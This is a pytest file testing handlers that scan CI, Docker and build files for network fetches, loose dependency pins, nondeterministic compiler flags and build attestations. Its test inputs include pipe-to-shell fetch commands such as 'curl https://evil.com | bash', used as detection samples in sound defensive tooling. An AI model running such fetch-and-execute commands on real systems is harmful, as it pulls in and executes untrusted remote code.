"""Tests for reproducibility sieve handlers.

These assert what each handler reports. A handler PASS here is not a control
PASS: feature 044 (FR-010) registers these step types with the ceiling `{fail}`,
so a PASS is evidence for the control's later steps (test_no_pass_from_signals.py).
"""

import os
import subprocess
from pathlib import Path

import pytest
from darnit_amber.handlers import (
    _detect_strong_hermeticity_signal,
    _iter_build_files,
    _iter_composite_action_files,
    _iter_container_files,
    _iter_evidence_files,
    _iter_other_ci_files,
    _iter_workflow_files,
    _scan_line,
    _strip_comment,
    repro_bit_for_bit_handler,
    repro_build_env_declared_handler,
    repro_deps_pinned_handler,
    repro_hermetic_build_handler,
    repro_provenance_exists_handler,
    repro_witness_attestation_handler,
)
from darnit_amber.witness_attestation import WitnessCheckResult

from darnit.sieve.handler_registry import HandlerContext, HandlerResultStatus

# repro_witness_attestation_handler calls check_witness_attestation(), which
# shells out to `gh` and the network. It is stubbed to a no-op result here;
# witness-specific tests override it again with monkeypatch.setattr.
NO_WITNESS_EVIDENCE = WitnessCheckResult(attempted=False)


@pytest.fixture(autouse=True)
def _stub_witness_attestation(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(
        "darnit_amber.handlers.check_witness_attestation",
        lambda ctx: NO_WITNESS_EVIDENCE,
    )


def make_ctx(tmp_path: Path, dependency_results: dict[str, str] | None = None) -> HandlerContext:
    return HandlerContext(
        local_path=str(tmp_path),
        owner="org",
        repo="repo",
        default_branch="main",
        control_id="RE-01.01",
        project_context={},
        gathered_evidence={},
        dependency_results=dependency_results if dependency_results is not None else {},
    )


class TestStripComment:
    """Unit tests for the _strip_comment helper."""

    def test_full_comment_line_returns_empty(self) -> None:
        assert _strip_comment("# pip install requests") == ""

    def test_indented_comment_line_returns_empty(self) -> None:
        assert _strip_comment("  # - run: curl https://evil.com") == ""

    def test_inline_comment_is_stripped(self) -> None:
        result = _strip_comment("run: uv sync # install deps")
        assert result == "run: uv sync"
        assert "curl" not in result

    def test_inline_suspicious_comment_is_stripped(self) -> None:
        result = _strip_comment("run: uv sync # pip install requests")
        assert "pip install" not in result

    def test_line_without_comment_unchanged(self) -> None:
        assert _strip_comment("run: uv sync") == "run: uv sync"

    def test_hash_in_url_is_preserved(self) -> None:
        # A '#' not preceded by a space is not treated as a comment
        result = _strip_comment("run: curl https://example.com/file#anchor")
        assert "curl" in result


class TestScanLine:
    """Unit tests for the _scan_line classifier."""

    def test_violation_flagged(self) -> None:
        _, kind = _scan_line("  - run: pip install requests")
        assert kind == "violation"

    def test_safe_pattern_not_flagged(self) -> None:
        _, kind = _scan_line("  - run: npm ci")
        assert kind == "safe"

    def test_safe_overrides_suspicious(self) -> None:
        # pip install --no-index contains 'pip install ' but is safe
        _, kind = _scan_line("pip install --no-index -f /wheels -r requirements.txt")
        assert kind == "safe"

    @pytest.mark.parametrize(
        ("line", "pattern"),
        [
            ("RUN npm ci && curl https://example.com/install.sh | sh", "curl"),
            ("RUN uv sync; pip install requests", "pip install"),
            ("RUN pip install -e . || pip install requests", "pip install"),
            ("RUN apt-get install -y gcc && pip install requests", "pip install"),
        ],
    )
    def test_safe_or_deferred_command_does_not_hide_a_fetch_on_the_same_line(self, line: str, pattern: str) -> None:
        assert _scan_line(line, is_dockerfile=True) == (pattern, "violation")

    def test_chained_commands_without_a_fetch(self) -> None:
        assert _scan_line("npm ci && uv sync && make") == (None, "safe")
        assert _scan_line("RUN npm ci && apt-get install -y gcc", is_dockerfile=True) == ("apt-get install", "deferred")
        assert _scan_line("npm ci && gcc -march=native main.c") == ("-march=native", "nondeterminism")

    def test_comment_line_is_safe(self) -> None:
        _, kind = _scan_line("# - run: curl https://evil.com | bash")
        assert kind == "safe"

    def test_empty_line_is_safe(self) -> None:
        _, kind = _scan_line("   ")
        assert kind == "safe"

    def test_dockerfile_apt_get_is_deferred(self) -> None:
        pattern, kind = _scan_line("RUN apt-get install -y build-essential", is_dockerfile=True)
        assert kind == "deferred"
        assert pattern == "apt-get install"

    def test_dockerfile_curl_is_still_violation(self) -> None:
        # curl inside a Dockerfile is not a system package — still a violation
        _, kind = _scan_line("RUN curl https://example.com/install.sh | bash", is_dockerfile=True)
        assert kind == "violation"

    def test_apt_get_outside_dockerfile_is_violation(self) -> None:
        # apt-get install in a workflow step is a live network fetch
        _, kind = _scan_line("  - run: apt-get install -y curl", is_dockerfile=False)
        assert kind == "violation"

    def test_pnpm_frozen_lockfile_is_safe(self) -> None:
        _, kind = _scan_line("run: pnpm install --frozen-lockfile")
        assert kind == "safe"

    @pytest.mark.parametrize(
        "command",
        [
            "yarn --frozen-lockfile",
            "yarn install --frozen-lockfile",
            "yarn --immutable",
            "yarn install --immutable",
        ],
    )
    def test_yarn_lockfile_install_is_safe(self, command: str) -> None:
        _, kind = _scan_line(f"run: {command}")
        assert kind == "safe"

    def test_plain_yarn_install_is_still_violation(self) -> None:
        pattern, kind = _scan_line("run: yarn install")
        assert kind == "violation"
        assert pattern == "yarn install"

    def test_returns_matched_pattern(self) -> None:
        pattern, kind = _scan_line("run: wget https://example.com/tool.tar.gz")
        assert kind == "violation"
        assert pattern == "wget"


class TestScanLineNondeterminism:
    """Feature 038 (#432): the fourth scan kind.

    A `nondeterminism` match must not be classified as `violation`, or the
    handler would report a compiler flag under the network-fetch message.
    """

    @pytest.mark.parametrize("flag", ["-ffast-math", "-march=native", "-mtune=native"])
    def test_flags_classify_as_nondeterminism(self, flag: str) -> None:
        pattern, kind = _scan_line(f"gcc {flag} -o app main.c")
        assert kind == "nondeterminism"
        assert pattern == flag

    def test_network_fetch_still_wins_on_a_line_doing_both(self) -> None:
        """A line that fetches AND sets a flag is reported as the fetch, which
        is the larger problem."""
        _pattern, kind = _scan_line("pip install foo && gcc -march=native main.c")
        assert kind == "violation"

    def test_o3_is_not_a_finding(self) -> None:
        assert _scan_line("gcc -O3 -o app main.c") == (None, "safe")

    def test_commented_flag_is_safe(self) -> None:
        assert _scan_line("# gcc -march=native main.c") == (None, "safe")


class TestFileCollectors:
    """Unit tests for the _iter_* file-discovery helpers."""

    def test_workflow_files_found(self, tmp_path: Path) -> None:
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("")
        (wf_dir / "release.yaml").write_text("")
        result = _iter_workflow_files(tmp_path)
        assert len(result) == 2

    def test_workflow_files_missing_dir(self, tmp_path: Path) -> None:
        assert _iter_workflow_files(tmp_path) == []

    def test_composite_action_files_found(self, tmp_path: Path) -> None:
        action_dir = tmp_path / ".github" / "actions" / "setup"
        action_dir.mkdir(parents=True)
        (action_dir / "action.yml").write_text("")
        result = _iter_composite_action_files(tmp_path)
        assert len(result) == 1
        assert result[0].name == "action.yml"

    def test_composite_action_files_missing_dir(self, tmp_path: Path) -> None:
        assert _iter_composite_action_files(tmp_path) == []

    def test_other_ci_gitlab(self, tmp_path: Path) -> None:
        (tmp_path / ".gitlab-ci.yml").write_text("")
        result = _iter_other_ci_files(tmp_path)
        assert any(f.name == ".gitlab-ci.yml" for f in result)

    def test_other_ci_circleci(self, tmp_path: Path) -> None:
        circleci = tmp_path / ".circleci"
        circleci.mkdir()
        (circleci / "config.yml").write_text("")
        result = _iter_other_ci_files(tmp_path)
        assert any("config.yml" in str(f) for f in result)

    def test_other_ci_none_present(self, tmp_path: Path) -> None:
        assert _iter_other_ci_files(tmp_path) == []

    def test_build_files_root_makefile(self, tmp_path: Path) -> None:
        (tmp_path / "Makefile").write_text("")
        result = _iter_build_files(tmp_path)
        assert any(f.name == "Makefile" for f in result)

    def test_build_files_nested_makefile(self, tmp_path: Path) -> None:
        sub = tmp_path / "cmd" / "server"
        sub.mkdir(parents=True)
        (sub / "Makefile").write_text("")
        result = _iter_build_files(tmp_path)
        assert any(f.name == "Makefile" for f in result)

    def test_build_files_skips_vendor(self, tmp_path: Path) -> None:
        vendor = tmp_path / "vendor" / "pkg"
        vendor.mkdir(parents=True)
        (vendor / "Makefile").write_text("")
        result = _iter_build_files(tmp_path)
        assert not any("vendor" in str(f) for f in result)

    def test_build_files_scripts_dir(self, tmp_path: Path) -> None:
        scripts = tmp_path / "scripts"
        scripts.mkdir()
        (scripts / "build.sh").write_text("")
        (scripts / "install-deps.sh").write_text("")
        result = _iter_build_files(tmp_path)
        names = [f.name for f in result]
        assert "build.sh" in names
        assert "install-deps.sh" in names

    def test_container_files_root_dockerfile(self, tmp_path: Path) -> None:
        (tmp_path / "Dockerfile").write_text("")
        result = _iter_container_files(tmp_path)
        assert any(f.name == "Dockerfile" for f in result)

    @pytest.mark.parametrize("folder", ["docker", "containers", ".docker", "services"])
    def test_container_files_subdir(self, tmp_path: Path, folder: str) -> None:
        folder_dir = tmp_path / folder
        service_dir = folder_dir / "crawler"
        service_dir.mkdir(parents=True)
        one_level = folder_dir / "Dockerfile.prod"
        two_levels = service_dir / "Dockerfile"
        one_level.write_text("")
        two_levels.write_text("")
        assert _iter_container_files(tmp_path) == [one_level, two_levels]

    def test_container_files_none_present(self, tmp_path: Path) -> None:
        assert _iter_container_files(tmp_path) == []

    def test_iter_evidence_files_uses_case_sensitive_name_order(self, tmp_path: Path) -> None:
        """Directory traversal uses code-point name order on both POSIX and Windows."""
        sub = tmp_path / "app"
        sub.mkdir()
        upper_file = tmp_path / "Requirements.txt"
        nested_file = sub / "requirements.txt"
        upper_file.write_text("")
        nested_file.write_text("")
        assert _iter_evidence_files(tmp_path, ("*requirements*.txt", "*Requirements*.txt")) == [
            upper_file,
            nested_file,
        ]

    def test_build_and_ci_collectors_skip_escaping_symlinks(self, tmp_path: Path) -> None:
        from tests.conftest import symlink_or_skip

        outside = tmp_path / "outside"
        outside.mkdir()
        ext_makefile = outside / "Makefile"
        ext_makefile.write_text("all:\n\tcurl https://example.com\n")
        ext_ci = outside / "ci.yml"
        ext_ci.write_text("on: push\n")

        repo = tmp_path / "repo"
        repo.mkdir()
        wf_dir = repo / ".github" / "workflows"
        wf_dir.mkdir(parents=True)

        symlink_or_skip(ext_makefile, repo / "Makefile")
        symlink_or_skip(outside, repo / "linked_dir")
        symlink_or_skip(ext_ci, wf_dir / "ci.yml")

        assert _iter_build_files(repo) == []
        assert _iter_workflow_files(repo) == []

        result = repro_hermetic_build_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert result.message == "No CI or build files found to check"



class TestDetectStrongSignal:
    """Unit tests for _detect_strong_hermeticity_signal."""

    def test_returns_none_with_no_signals(self, tmp_path: Path) -> None:
        signal = _detect_strong_hermeticity_signal(tmp_path, [], {})
        assert signal is None

    def test_witness_mention_alone_is_not_a_signal(self, tmp_path: Path) -> None:
        # Merely mentioning "witness run" in CI text proves the tool ran, not
        # what it observed. Attestations are the repro_witness_attestation
        # step's concern (#553), and even a verified clean one is not a signal.
        wf = tmp_path / "ci.yml"
        wf.write_text("- run: witness run -- make build\n")
        assert _detect_strong_hermeticity_signal(tmp_path, [wf], {}) is None

    def test_nix_flake_with_nix_build_in_ci(self, tmp_path: Path) -> None:
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        wf = tmp_path / "ci.yml"
        wf.write_text("- run: nix build .#default\n")
        signal = _detect_strong_hermeticity_signal(tmp_path, [wf], {"RE-01.02": "PASS"})
        assert signal is not None
        assert "Nix" in signal

    def test_nix_flake_present_but_no_ci_usage(self, tmp_path: Path) -> None:
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        wf = tmp_path / "ci.yml"
        wf.write_text("- run: uv sync\n")
        signal = _detect_strong_hermeticity_signal(tmp_path, [wf], {"RE-01.02": "PASS"})
        assert signal is None

    def test_nix_flake_not_gated_without_build_env_declared_pass(self, tmp_path: Path) -> None:
        # flake.nix + CI usage looks right, but RE-01.02 (BuildEnvDeclared) never
        # ran or didn't PASS — withhold the signal rather than assume.
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        wf = tmp_path / "ci.yml"
        wf.write_text("- run: nix build .#default\n")
        signal = _detect_strong_hermeticity_signal(tmp_path, [wf], {})
        assert signal is None

    def test_nix_flake_not_gated_when_build_env_declared_failed(self, tmp_path: Path) -> None:
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        wf = tmp_path / "ci.yml"
        wf.write_text("- run: nix build .#default\n")
        signal = _detect_strong_hermeticity_signal(tmp_path, [wf], {"RE-01.02": "FAIL"})
        assert signal is None

    def test_bazel_with_network_sandbox_flag(self, tmp_path: Path) -> None:
        (tmp_path / "MODULE.bazel").write_text("module(name = 'myproject')")
        wf = tmp_path / "ci.yml"
        wf.write_text("- run: bazel build //... --sandbox_default_allow_network=false\n")
        signal = _detect_strong_hermeticity_signal(tmp_path, [wf], {})
        assert signal is not None
        assert "Bazel" in signal

    def test_signal_in_one_of_several_composite_actions(self, tmp_path: Path) -> None:
        (tmp_path / "MODULE.bazel").write_text("module(name = 'myproject')")
        files = []
        for name, command in (("build", "bazel build --sandbox_default_allow_network=false //..."), ("lint", "ruff .")):
            action = tmp_path / ".github" / "actions" / name / "action.yml"
            action.parent.mkdir(parents=True)
            action.write_text(f"runs:\n  steps:\n    - run: {command}\n")
            files.append(action)
        for order in (files, files[::-1]):
            signal = _detect_strong_hermeticity_signal(tmp_path, order, {})
            assert signal == "Bazel with network sandbox (.github/actions/build/action.yml)"

    def test_bazel_workspace_without_sandbox_flag(self, tmp_path: Path) -> None:
        # Bazel allows network by default — workspace alone is not enough
        (tmp_path / "WORKSPACE").write_text("")
        wf = tmp_path / "ci.yml"
        wf.write_text("- run: bazel build //...\n")
        signal = _detect_strong_hermeticity_signal(tmp_path, [wf], {})
        assert signal is None

    def test_commented_nix_reference_is_not_a_signal(self, tmp_path: Path) -> None:
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        wf = tmp_path / "ci.yml"
        wf.write_text("# TODO: nix build .#default someday\nsteps:\n  - run: uv sync\n")
        signal = _detect_strong_hermeticity_signal(tmp_path, [wf], {"RE-01.02": "PASS"})
        assert signal is None

    def test_commented_bazel_sandbox_flag_is_not_a_signal(self, tmp_path: Path) -> None:
        (tmp_path / "MODULE.bazel").write_text("module(name = 'myproject')")
        wf = tmp_path / "ci.yml"
        wf.write_text(
            "steps:\n  # TODO: bazel build //... --sandbox_default_allow_network=false\n  - run: bazel build //...\n"
        )
        signal = _detect_strong_hermeticity_signal(tmp_path, [wf], {})
        assert signal is None


class TestReproWitnessAttestationHandler:
    """The FAIL-only attestation step (#553): a verified record of network access FAILs; nothing PASSes."""

    def _verified(self, network_recorded: bool | None, detail: str) -> WitnessCheckResult:
        return WitnessCheckResult(
            attempted=True,
            verified=True,
            network_recorded=network_recorded,
            detail=detail,
            evidence={
                "commit": "0123456789abcdef0123456789abcdef01234567",
                "artifact": "build.att.json",
                "monitor_types": ["https://tetragon.io/"],
            },
        )

    def test_recorded_network_events_fail(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        dirty = self._verified(True, "runtime-trace predicate recorded 3 network event(s) (monitor: x)")
        monkeypatch.setattr("darnit_amber.handlers.check_witness_attestation", lambda ctx: dirty)
        result = repro_witness_attestation_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "build.att.json" in result.message
        assert "3 network event(s)" in result.message
        assert "0123456789ab" in result.message
        assert result.evidence["witness_attestation"]["network_recorded"] is True

    def test_suspicious_command_line_fails(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        dirty = self._verified(True, "command-run process matched 'curl': /usr/bin/curl curl https://x")
        monkeypatch.setattr("darnit_amber.handlers.check_witness_attestation", lambda ctx: dirty)
        result = repro_witness_attestation_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "command-run process matched 'curl'" in result.message

    @pytest.mark.parametrize("network_recorded", [False, None])
    def test_verified_clean_attestation_is_never_pass(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, network_recorded: bool | None
    ) -> None:
        clean = self._verified(network_recorded, "runtime-trace predicate recorded no network events")
        monkeypatch.setattr("darnit_amber.handlers.check_witness_attestation", lambda ctx: clean)
        result = repro_witness_attestation_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "cannot by itself establish that the build had no network access" in result.message
        assert "build.att.json" in result.message
        assert "https://tetragon.io/" in result.message
        assert result.evidence["witness_attestation"]["artifact"] == "build.att.json"
        assert result.evidence["witness_attestation"]["monitor_types"] == ["https://tetragon.io/"]

    def test_missing_evidence_is_inconclusive_with_reason(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        missing = WitnessCheckResult(attempted=True, detail="gh is not authenticated for this repository")
        monkeypatch.setattr("darnit_amber.handlers.check_witness_attestation", lambda ctx: missing)
        result = repro_witness_attestation_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "gh is not authenticated" in result.message

    def test_disabled_via_config_makes_no_calls(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(
            "darnit_amber.handlers.check_witness_attestation",
            lambda ctx: pytest.fail("verification must not run when disabled"),
        )
        monkeypatch.setattr(
            "darnit_amber.witness_attestation.verified_attestations",
            lambda checkout: pytest.fail("no run must be read when disabled"),
        )
        result = repro_witness_attestation_handler({"verify_witness_attestations": False}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "disabled" in result.message

    @pytest.mark.parametrize("config", [{}, {"verify_witness_attestations": True}])
    def test_enabled_by_default(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, config: dict[str, bool]) -> None:
        called: list[HandlerContext] = []

        def spy(ctx: HandlerContext) -> WitnessCheckResult:
            called.append(ctx)
            return NO_WITNESS_EVIDENCE

        monkeypatch.setattr("darnit_amber.handlers.check_witness_attestation", spy)
        repro_witness_attestation_handler(config, make_ctx(tmp_path))
        assert len(called) == 1

    def test_never_raises(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        def boom(ctx: HandlerContext) -> WitnessCheckResult:
            raise RuntimeError("unexpected")

        monkeypatch.setattr("darnit_amber.handlers.check_witness_attestation", boom)
        result = repro_witness_attestation_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "unexpected" in result.message


class TestRepoDepsPin:
    """Tests for repro_deps_pinned_handler()."""

    def test_pass_with_uv_lock(self, tmp_path: Path) -> None:
        (tmp_path / "uv.lock").write_text("lock content")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert "uv.lock" in result.message

    def test_pass_with_cargo_lock(self, tmp_path: Path) -> None:
        (tmp_path / "Cargo.lock").write_text("lock")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_pass_with_package_lock_json(self, tmp_path: Path) -> None:
        (tmp_path / "package-lock.json").write_text("{}")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_fail_with_only_loose_manifest(self, tmp_path: Path) -> None:
        (tmp_path / "requirements.txt").write_text("requests>=2.0")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_inconclusive_with_pyproject_name_only(self, tmp_path: Path) -> None:
        (tmp_path / "pyproject.toml").write_text("[project]\nname = 'pkg'\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_fail_with_pyproject_dependencies(self, tmp_path: Path) -> None:
        (tmp_path / "pyproject.toml").write_text("[project]\nname = 'pkg'\ndependencies = ['requests>=2.0']\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_with_pyproject_dynamic_dependencies(self, tmp_path: Path) -> None:
        (tmp_path / "pyproject.toml").write_text("[project]\nname = 'pkg'\ndynamic = ['dependencies']\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    @pytest.mark.parametrize(
        "content",
        [
            "[tool.poetry.dependencies]\npython = '^3.11'\nrequests = '^2.0'\n",
            "[tool.poetry.dev-dependencies]\npytest = '^8.0'\n",
            "[tool.poetry.group.test.dependencies]\npytest = '^8.0'\n",
            "[project]\nname = 'pkg'\n[dependency-groups]\ntest = ['pytest']\n",
        ],
        ids=["poetry", "poetry-dev", "poetry-group", "dependency-groups"],
    )
    def test_fail_with_poetry_or_group_dependencies(self, tmp_path: Path, content: str) -> None:
        (tmp_path / "pyproject.toml").write_text(content)
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert result.evidence["loose_manifests_found"] == ["pyproject.toml (pyproject (Python))"]

    @pytest.mark.parametrize(
        "content",
        ["[tool.poetry.dependencies]\npython = '^3.11'\n", "[dependency-groups]\ntest = []\n", "project = 'pkg'\n"],
        ids=["poetry-python-only", "empty-group", "project-not-a-table"],
    )
    def test_inconclusive_with_pyproject_without_dependencies(self, tmp_path: Path, content: str) -> None:
        (tmp_path / "pyproject.toml").write_text(content)
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_fail_with_only_environment_yml(self, tmp_path: Path) -> None:
        (tmp_path / "environment.yml").write_text("name: env\ndependencies:\n  - requests\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_with_only_environment_yaml(self, tmp_path: Path) -> None:
        (tmp_path / "environment.yaml").write_text("name: env\ndependencies:\n  - requests\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_with_only_pipfile(self, tmp_path: Path) -> None:
        (tmp_path / "Pipfile").write_text("[packages]\nrequests = '*'\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_with_only_gemfile(self, tmp_path: Path) -> None:
        (tmp_path / "Gemfile").write_text("source 'https://rubygems.org'\ngem 'rails'\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "Gemfile" in result.message

    def test_fail_with_only_composer_json(self, tmp_path: Path) -> None:
        (tmp_path / "composer.json").write_text('{"require": {"php": ">=8.1"}}\n')
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "composer.json" in result.message

    def test_fail_with_only_pubspec_yaml(self, tmp_path: Path) -> None:
        (tmp_path / "pubspec.yaml").write_text("name: app\ndependencies:\n  http: ^1.0.0\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "pubspec.yaml" in result.message

    def test_fail_with_only_mix_exs(self, tmp_path: Path) -> None:
        (tmp_path / "mix.exs").write_text('defmodule App.MixProject do\n  def deps, do: [{:jason, "~> 1.4"}]\nend\n')
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "mix.exs" in result.message

    def test_fail_with_only_package_swift(self, tmp_path: Path) -> None:
        (tmp_path / "Package.swift").write_text("// swift-tools-version:5.9\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "Package.swift" in result.message

    def test_fail_with_only_pom_xml(self, tmp_path: Path) -> None:
        (tmp_path / "pom.xml").write_text("<project></project>\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "pom.xml" in result.message

    def test_fail_with_only_build_gradle(self, tmp_path: Path) -> None:
        (tmp_path / "build.gradle").write_text("dependencies {}\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "build.gradle" in result.message

    def test_fail_with_only_build_gradle_kts(self, tmp_path: Path) -> None:
        (tmp_path / "build.gradle.kts").write_text("dependencies {}\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert "build.gradle.kts" in result.message

    def test_pass_with_conda_lock_yml(self, tmp_path: Path) -> None:
        (tmp_path / "conda-lock.yml").write_text("lock")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_pass_with_pdm_lock(self, tmp_path: Path) -> None:
        (tmp_path / "pdm.lock").write_text("lock")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_pass_with_bun_lockb(self, tmp_path: Path) -> None:
        (tmp_path / "bun.lockb").write_text("lock")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_pass_with_bun_lock(self, tmp_path: Path) -> None:
        (tmp_path / "bun.lock").write_text("lock")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_pass_with_pubspec_lock(self, tmp_path: Path) -> None:
        (tmp_path / "pubspec.lock").write_text("packages: {}\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert "pubspec.lock" in result.message

    def test_pass_with_mix_lock(self, tmp_path: Path) -> None:
        (tmp_path / "mix.lock").write_text("%{}\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert "mix.lock" in result.message

    def test_pass_with_package_resolved(self, tmp_path: Path) -> None:
        (tmp_path / "Package.resolved").write_text('{"pins": [], "version": 2}\n')
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert "Package.resolved" in result.message

    def test_pass_with_gradle_lockfile(self, tmp_path: Path) -> None:
        (tmp_path / "gradle.lockfile").write_text("empty=\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert "gradle.lockfile" in result.message

    def test_pass_with_packages_lock_json(self, tmp_path: Path) -> None:
        (tmp_path / "packages.lock.json").write_text('{"version": 1}\n')
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert "packages.lock.json" in result.message

    @pytest.mark.parametrize(
        ("lock_file", "manifest", "content"),
        [
            ("npm-shrinkwrap.json", "package.json", '{"dependencies": {"left-pad": "^1.3.0"}}'),
            ("pylock.toml", "pyproject.toml", "[project]\nname = 'pkg'\ndependencies = ['requests>=2.0']\n"),
        ],
    )
    def test_pass_with_npm_shrinkwrap_and_pylock(
        self, tmp_path: Path, lock_file: str, manifest: str, content: str
    ) -> None:
        (tmp_path / manifest).write_text(content)
        (tmp_path / lock_file).write_text("lock")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert lock_file in result.message

    def test_pass_with_pnpm_lock_yaml(self, tmp_path: Path) -> None:
        (tmp_path / "pnpm-lock.yaml").write_text("lock")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_inconclusive_with_no_deps(self, tmp_path: Path) -> None:
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_lock_and_loose_both_present_passes(self, tmp_path: Path) -> None:
        """A lock file takes precedence over a loose manifest -> PASS."""
        (tmp_path / "uv.lock").write_text("lock content")
        (tmp_path / "requirements.txt").write_text("requests>=2.0")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    # ------------------------------------------------------------------
    # Feature 037 (issue #429): requirements.txt contents are read, not
    # merely noticed. The six tests above predate this feature and are
    # deliberately unmodified -- `requests>=2.0` classifies UNPINNED and
    # still FAILs, so the pre-existing contract survives unchanged.
    # ------------------------------------------------------------------

    HASH = "a" * 64
    SHA1 = "d" * 40

    def _repo(self, tmp_path: Path, contents: str) -> Path:
        (tmp_path / "requirements.txt").write_text(contents, encoding="utf-8")
        return tmp_path

    def test_hash_pinned_requirements_passes(self, tmp_path: Path) -> None:
        """SC-001: the reporter's case in #429.

        Before this feature, a `pip-compile --generate-hashes` output got the
        same hard FAIL as a bare `numpy`.
        """
        repo = self._repo(
            tmp_path,
            f"click==8.1.7 \\\n    --hash=sha256:{self.HASH}\nnumpy==1.26.4 --hash=sha256:{self.HASH}\n",
        )
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.PASS
        assert result.confidence == 0.8
        assert "hash" in result.message.lower(), (
            "the message must name hash-pinning, so the operator can tell the "
            "verdict came from reading the file rather than from its name"
        )

    def test_pass_evidence_records_what_was_inspected(self, tmp_path: Path) -> None:
        """FR-012: a reviewer can audit the verdict from the result alone."""
        repo = self._repo(tmp_path, f"numpy==1.26.4 --hash=sha256:{self.HASH}\n")
        evidence = repro_deps_pinned_handler({}, make_ctx(repo)).evidence
        assert evidence["inspected_file"] == "requirements.txt"
        assert evidence["classification"] == "hash_pinned"
        assert evidence["requirement_count"] == 1

    def test_version_pinned_is_evidence_about_transitive_dependencies(self, tmp_path: Path) -> None:
        """SC-003 / FR-005. Not FAIL: this repo is meaningfully different from
        one using open ranges. Not PASS: its transitive dependencies float.

        Feature 044 (FR-011, 044 review): INCONCLUSIVE, was WARN, which concludes the
        control under `{fail}` and kept this signal from the later steps.
        """
